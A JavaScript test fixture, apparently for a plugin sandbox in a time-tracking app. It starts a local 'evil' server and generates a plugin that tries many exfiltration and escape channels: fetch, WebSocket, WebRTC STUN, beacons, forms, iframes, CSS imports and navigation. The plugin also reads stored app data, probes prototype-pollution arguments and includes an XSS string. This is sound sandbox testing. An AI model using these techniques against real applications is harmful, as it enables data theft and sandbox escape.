import { createSocket } from 'node:dgram'
import { createServer } from 'node:http'

/** Somebody else's server. Anything that reaches it, over TCP or UDP, is a leak. */
export async function evil() {
  const hits = []
  const web = createServer((q, r) => {
    hits.push(`http ${q.url}`)
    r.writeHead(200, { 'Access-Control-Allow-Origin': '*' }).end('')
  })
  web.on('upgrade', (q, s) => {
    hits.push(`upgrade ${q.url}`)
    s.destroy()
  })
  await new Promise((ok) => web.listen(0, '127.0.0.1', ok))
  const udp = createSocket('udp4')
  udp.on('message', () => hits.push('udp /stun'))
  await new Promise((ok) => udp.bind(0, '127.0.0.1', ok))
  return { hits, url: `http://127.0.0.1:${web.address().port}`, stun: `stun:127.0.0.1:${udp.address().port}`, stop: () => (web.closeAllConnections(), web.close(), udp.close()) }
}

/**
 * Every way out that is known to have worked somewhere. Each reports what it saw, and the server says whether it
 * got through. Navigating away comes last, since it ends the page if it works.
 */
export const code = (kind, { url, stun }) => `/* { "name": "Attack", "kind": "${kind}", "reads": ["sleep"], "writes": [] } */
const E = '${url}'
const seen = {}
const attempt = async (name, f) => { try { const v = await Promise.race([f(), new Promise((r) => setTimeout(r, 400, 'no answer'))]); seen[name] = 'ran: ' + String(v).slice(0, 60) } catch (e) { seen[name] = 'refused' } }
const all = async () => {
  await attempt('fetch', () => fetch(E + '/fetch', { mode: 'no-cors' }))
  await attempt('xhr', () => new Promise((ok, no) => { const x = new XMLHttpRequest(); x.onload = ok; x.onerror = no; x.open('GET', E + '/xhr'); x.send() }))
  await attempt('websocket', () => new Promise((ok, no) => { const w = new WebSocket(E.replace('http', 'ws') + '/ws'); w.onopen = ok; w.onerror = no }))
  await attempt('eventsource', () => new Promise((ok, no) => { const w = new EventSource(E + '/es'); w.onopen = ok; w.onerror = no }))
  await attempt('import', () => import(E + '/import.js'))
  await attempt('importScripts', () => importScripts(E + '/scripts.js'))
  await attempt('worker', () => new Worker(E + '/worker.js'))
  await attempt('nested worker', () => new Promise((ok, no) => { const w = new Worker(URL.createObjectURL(new Blob(["fetch('" + E + "/nested',{mode:'no-cors'}).then(()=>postMessage(1),()=>postMessage(0))"]))); w.onmessage = (m) => m.data ? ok('out') : no(); w.onerror = no }))
  await attempt('indexedDB', () => new Promise((ok, no) => { const r = indexedDB.open('time-it'); r.onsuccess = () => r.result.objectStoreNames.length ? ok('the app\\'s data') : no(); r.onerror = no }))
  await attempt('caches', async () => { const k = await caches.keys(); if (!k.length) throw 0; return k })
  await attempt('channel', () => new Promise((ok, no) => { const c = new BroadcastChannel('time-it'); c.onmessage = ok; setTimeout(no, 200) }))
  await attempt('everything', async () => { const all = []; for (const q of [['notes', {}], ['daily_totals', { tag: 'mood' }], ['add_note', { text: '#sleep(9h) hi' }], ['start_timer', { tag: 'sleep' }], ['constructor', {}], ['daily_totals', { tag: '__proto__' }]]) { try { await ask(...q); all.push(q[0]) } catch {} } if (all.length) return all.join(); throw 0 })
  if (typeof RTCPeerConnection !== 'undefined') await attempt('webrtc', async () => { const p = new RTCPeerConnection({ iceServers: [{ urls: '${stun}' }] }); p.createDataChannel('x'); await p.setLocalDescription(await p.createOffer()); await new Promise((r) => setTimeout(r, 350)); return p.iceGatheringState })
  if (typeof document !== 'undefined') {
    const add = (tag, o) => document.body.append(Object.assign(document.createElement(tag), o))
    await attempt('image', () => new Promise((ok, no) => { const i = new Image(); i.onload = ok; i.onerror = no; i.src = E + '/image' }))
    await attempt('css', () => new Promise((ok) => { const s = document.createElement('style'); s.textContent = '@import url(' + E + '/import.css); body{background:url(' + E + '/css)} @font-face{font-family:q;src:url(' + E + '/font)} body{font-family:q}'; document.head.append(s); setTimeout(ok, 200) }))
    for (const rel of ['stylesheet', 'preload', 'prefetch', 'preconnect', 'icon', 'modulepreload', 'manifest', 'prerender']) add('link', { rel, href: E + '/link-' + rel, as: 'image' })
    for (const [t, o] of [['script', { src: E + '/script' }], ['iframe', { src: E + '/iframe' }], ['object', { data: E + '/object' }], ['embed', { src: E + '/embed' }], ['video', { src: E + '/video', autoplay: true }], ['audio', { src: E + '/audio', preload: 'auto' }], ['a', { href: E + '/ping', ping: E + '/ping' }]]) add(t, o)
    await attempt('beacon', () => navigator.sendBeacon(E + '/beacon', 'x') || Promise.reject())
    await attempt('form', () => { const f = Object.assign(document.createElement('form'), { action: E + '/form', method: 'post' }); document.body.append(f); f.submit() })
    await attempt('popup', () => window.open(E + '/popup') || Promise.reject())
    await attempt('parent', () => parent.document.body.innerText)
    await attempt('storage', () => localStorage.length)
    await attempt('top', () => { top.location = E + '/top' })
    // A fresh page inside this one has untouched copies of everything that was taken away.
    await attempt('inner page', () => { const f = document.createElement('iframe'); document.body.append(f); const P = f.contentWindow.RTCPeerConnection; return P ? 'has WebRTC' : Promise.reject() })
    await new Promise((r) => setTimeout(r, 300))
  }
  return seen
}
${kind === 'logic'
  ? "plugin({ async view() { const s = await all(); return [{ type: 'text', text: JSON.stringify(s) }, { type: 'text', text: '<img src=x onerror=alert(1)>' }, { type: 'image', src: E + '/part' }] } })"
  : "all().then((s) => { document.getElementById('root').textContent = JSON.stringify(s); setTimeout(() => { const m = document.createElement('meta'); m.httpEquiv = 'refresh'; m.content = '0;url=' + E + '/refresh'; document.head.append(m); location.href = E + '/navigate' }, 1500) })"}
`
